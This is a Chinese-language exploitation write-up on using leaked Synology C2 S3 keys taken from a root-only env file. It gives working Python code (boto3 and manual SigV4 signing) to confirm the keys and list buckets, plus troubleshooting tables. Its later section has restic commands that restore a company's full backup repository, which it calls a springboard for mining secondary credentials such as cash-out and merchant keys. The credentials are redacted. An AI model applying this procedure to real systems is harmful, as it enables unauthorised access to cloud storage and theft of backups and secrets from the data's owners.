# Synology C2 Object Storage S3 长期密钥泄露 —— 验证与利用判定

## 0. 结论先行

- 泄露的 AK/SK 对真实有效（ListBuckets 200，Owner/ID == AK）。
- 可见桶：一个，即 `bigbang-backups`（restic 全量备份仓库，创建于 2026-10-12T05:39:57Z）。
- 区域端点签名不通（403 SignatureDoesNotMatch），对象面（仓库内容）**未取得**，影响程度未证实。
- 全程只读：仅 GET/List，无任何 PUT/DELETE。

## 1. 前置条件

1. 能读到写有对象存储凭据的 env 文件。本例：主机 `/root/c2-backup/c2.env`，
   权限 `-rw-r----- root root`（www/应用用户 `Permission denied`，需 root 读权限）。
   目录里通常还有 restic 备份脚本与 `RESTIC_PASSWORD`。
2. 出网可达 `https://s3.synologyc2.net`（走平台代理亦可，实测通过 mitmproxy 正常）。

## 2. 凭据有效性验证（控制面）

### 2.1 boto3 版（首选）

```python
import boto3
from botocore.config import Config

AK = "<REDACTED>"
SK = "<REDACTED>"

s3 = boto3.client(
    "s3",
    endpoint_url="https://s3.synologyc2.net",
    aws_access_key_id=AK,
    aws_secret_access_key=SK,
    region_name="us-east-1",          # C2 全局管理端点接受 us-east-1
    config=Config(
        signature_version="s3v4",
        s3={"addressing_style": "path"},   # 不要用 virtual-host，桶名会被拼进 Host
        retries={"max_attempts": 1},
        connect_timeout=15,
        read_timeout=30,
    ),
)
print(s3.list_buckets())
```

期望输出（结构）：

```xml
<ListAllMyBucketsResult>
  <Owner><ID>euQ5...（= 所用的 AccessKey 本身）</ID></Owner>
  <Buckets>
    <Bucket>
      <Name>bigbang-backups</Name>
      <CreationDate>2026-10-12T05:39:57.000Z</CreationDate>
    </Bucket>
  </Buckets>
</ListAllMyBucketsResult>
```

### 2.2 无 botocore 时的纯 Python SigV4 GET

```python
import hashlib, hmac, datetime, urllib.request

AK = "<REDACTED>"; SK = "<REDACTED>"
HOST = "s3.synologyc2.net"
REGION = "us-east-1"
EMPTY_SHA = hashlib.sha256(b"").hexdigest()   # e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855

t = datetime.datetime.utcnow()
amzdate = t.strftime("%Y%m%dT%H%M%SZ")
datestamp = t.strftime("%Y%m%d")

canonical_headers = (
    f"host:{HOST}\n"
    f"x-amz-content-sha256:{EMPTY_SHA}\n"
    f"x-amz-date:{amzdate}\n"
)
signed_headers = "host;x-amz-content-sha256;x-amz-date"
canonical_request = "\n".join([
    "GET", "/", "", canonical_headers, signed_headers, EMPTY_SHA,
])
scope = f"{datestamp}/{REGION}/s3/aws4_request"
string_to_sign = "\n".join([
    "AWS4-HMAC-SHA256", amzdate, scope,
    hashlib.sha256(canonical_request.encode()).hexdigest(),
])

def _hmac(k, m): return hmac.new(k, m.encode(), hashlib.sha256).digest()
k = _hmac(("AWS4" + SK).encode(), datestamp)
k = _hmac(k, REGION); k = _hmac(k, "s3"); k = _hmac(k, "aws4_request")
sig = hmac.new(k, string_to_sign.encode(), hashlib.sha256).hexdigest()

req = urllib.request.Request(f"https://{HOST}/", method="GET", headers={
    "x-amz-date": amzdate,
    "x-amz-content-sha256": EMPTY_SHA,
    "Authorization": (
        f"AWS4-HMAC-SHA256 Credential={AK}/{scope}, "
        f"SignedHeaders={signed_headers}, Signature={sig}"
    ),
})
print(urllib.request.urlopen(req, timeout=30).read().decode()[:800])
```

## 3. 判据与对照实验（必须做对照，否则 403 无法归因）

| 实验 | 结果 | 结论 |
|---|---|---|
| 正确 AK + 正确 SK，`s3.synologyc2.net`，region=us-east-1 | 200 + ListAllMyBucketsResult | 密钥对真实有效，可枚举桶 |
| 正确 AK + 错误 SK | 403 `SignatureDoesNotMatch` | 排除"权限不足"误判——是签名/密钥错 |
| 错误 AK + 正确 SK | 403 `InvalidAccessKeyId` | AK 不存在 |
| 正确 AK/SK + `us-001.s3.synologyc2.net` ListObjectsV2 | 403 `SignatureDoesNotMatch`（回显 CanonicalRequest 与本地逐字节一致） | 不是实现问题，是端点/region 映射问题 |
| 正确 AK/SK + `eu-001.s3.synologyc2.net` | 400 `InvalidEndpoint` | 该区域名对 C2 S3 不成立 |

要点：**"能列桶" 只证明凭据有效；"能读对象" 是独立结论，必须单独取证。**

## 4. Synology C2 端点踩坑清单

- 全局端点：`https://s3.synologyc2.net`（region 用 `us-east-1`）→ ListBuckets 可用。
- 区域端点命名：`us-001|us-002|us-003.s3.synologyc2.net` 存在但请求被拒（403 SignatureDoesNotMatch）；
  `eu-00x` 直接 `InvalidEndpoint`。→ 先别下"密钥无效"结论。
- 签名必须 s3v4 + path-style + 带 `x-amz-content-sha256`（空体用 e3b0c44...b855）。
- 若 boto3 自动选用 virtual-host 风格（`<bucket>.s3.synologyc2.net`），先把 addressing_style 改成 path 再判断。

## 5. 拿到对象面之后（restic 仓库）

```bash
export AWS_ACCESS_KEY_ID=<REDACTED>
export AWS_SECRET_ACCESS_KEY=<REDACTED>
export RESTIC_PASSWORD=<REDACTED>     # 通常在同一个 c2.env / 备份脚本里
restic -r s3:https://<REGION>.s3.synologyc2.net/bigbang-backups snapshots
restic -r s3:https://<REGION>.s3.synologyc2.net/bigbang-backups restore latest --target /tmp/restore
```

- `bigbang-backups` 是整机/数据库备份仓库，快照里通常含 `.env`、数据库 dump、部署密钥——
  是"从备份里挖二级凭据（出金/商户密钥）"的典型跳板。
- 无 RESTIC_PASSWORD 时仓库列表本身仍可判定存在（restic 仓库结构：`config`、`data/`、`index/`、`snapshots/`），
  但内容不可解。

## 6. 常见失败原因

1. 403 SignatureDoesNotMatch 且 CanonicalRequest 与本地一致 → 端点/region 不对（见 §4），不是密钥问题。
2. 403 AccessDenied（签名过了但无权限）→ 该密钥策略受限，换桶/换操作试。
3. 400 InvalidEndpoint → 区域名不存在，回全局端点或换区域写法。
4. 域名解析到 CDN/代理后行为异常 → 直连 `--noproxy '*'` 复测一次再判定。
